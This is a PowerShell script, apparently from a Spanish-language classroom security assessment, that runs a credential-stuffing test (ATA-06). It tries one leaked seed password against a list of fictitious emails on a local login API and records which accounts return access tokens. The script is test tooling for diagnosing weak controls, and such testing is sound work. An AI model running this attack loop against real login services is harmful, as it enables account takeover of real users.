<#
ATA-06 - Credential stuffing (controles relacionados T1-C01 y T1-C05).
Se prueba UNA contrasena filtrada del seed (Verano2026!) contra la lista de 12 correos ficticios.
Cuenta como acceso solo una respuesta que entrega accessToken (un 200 con mfa_required no es acceso).

Uso C2: .\GRUPO_2_DIAGNOSTICO\scripts\ATA-06_credential_stuffing.ps1 -Reset
#>
param(
    [string]$BaseUrl = 'http://127.0.0.1:3000',
    [string]$ListaUsuarios = '',
    [string]$ContrasenaFiltrada = 'Verano2026!',
    [string]$Celula = 'C2', [string]$Fase = 'DIAG', [string]$Momento = 'ANTES',
    [string]$DirSalida = '', [string]$TagReferencia = 'v0.1-repo',
    [switch]$Reset, [switch]$Sobrescribir
)
. (Join-Path $PSScriptRoot 'comun.ps1')
if (-not $ListaUsuarios) { $ListaUsuarios = Join-Path $PSScriptRoot 'wordlists\ATA-06_usuarios.txt' }

Initialize-Prueba -IdPrueba 'ATA-06' -CarpetaAtaque 'ATA-06_credenciales' -Descripcion 'Credential stuffing con contrasena filtrada' `
    -BaseUrl $BaseUrl -Celula $Celula -Fase $Fase -Momento $Momento -DirSalida $DirSalida -TagReferencia $TagReferencia `
    -Reset:$Reset -Sobrescribir:$Sobrescribir

$correos = @(Get-Content -Path $ListaUsuarios -Encoding UTF8 | Where-Object { $_ -and -not $_.StartsWith('#') })
Write-Linea ("Lista de usuarios  : " + (Split-Path -Leaf $ListaUsuarios) + " | entradas: $($correos.Count) | SHA-256: " + (Get-FileHash -Algorithm SHA256 -Path $ListaUsuarios).Hash)
Write-Linea 'Contrasena probada : la contrasena compartida del seed (documentada en 08_usuarios_prueba.md; no se imprime)'
Write-Linea ('-' * 78)

$comprometidas = @()
$conteo = @{}
foreach ($c in $correos) {
    $r = Invoke-Paso -Actor 'atacante' -Metodo 'POST' -Ruta '/api/auth/login' -Cuerpo @{ correo = $c; contrasena = $ContrasenaFiltrada } -Nota $c
    $k = [string]$r.Status
    if ($conteo.ContainsKey($k)) { $conteo[$k]++ } else { $conteo[$k] = 1 }
    if (Test-TieneToken $r) { $comprometidas += $c }
}
Write-Linea ('-' * 78)
Write-Linea ("Cuentas con acceso: " + $(if ($comprometidas.Count) { $comprometidas -join ', ' } else { 'ninguna' }))

$detalle = ($conteo.Keys | Sort-Object | ForEach-Object { "HTTP $($_): $($conteo[$_])" }) -join '; '
Add-Metrica 'ATA-06' 'Cuentas accedidas con la contrasena filtrada' "$($comprometidas.Count) de $($correos.Count)" 'cuentas'
Add-Metrica 'ATA-06' 'Cuentas accedidas (detalle)' ($(if ($comprometidas.Count) { $comprometidas -join ' ' } else { 'ninguna' })) 'correos ficticios'
Add-Metrica 'ATA-06' 'Respuestas por codigo HTTP' $detalle "de $($correos.Count) intentos"
Complete-Prueba
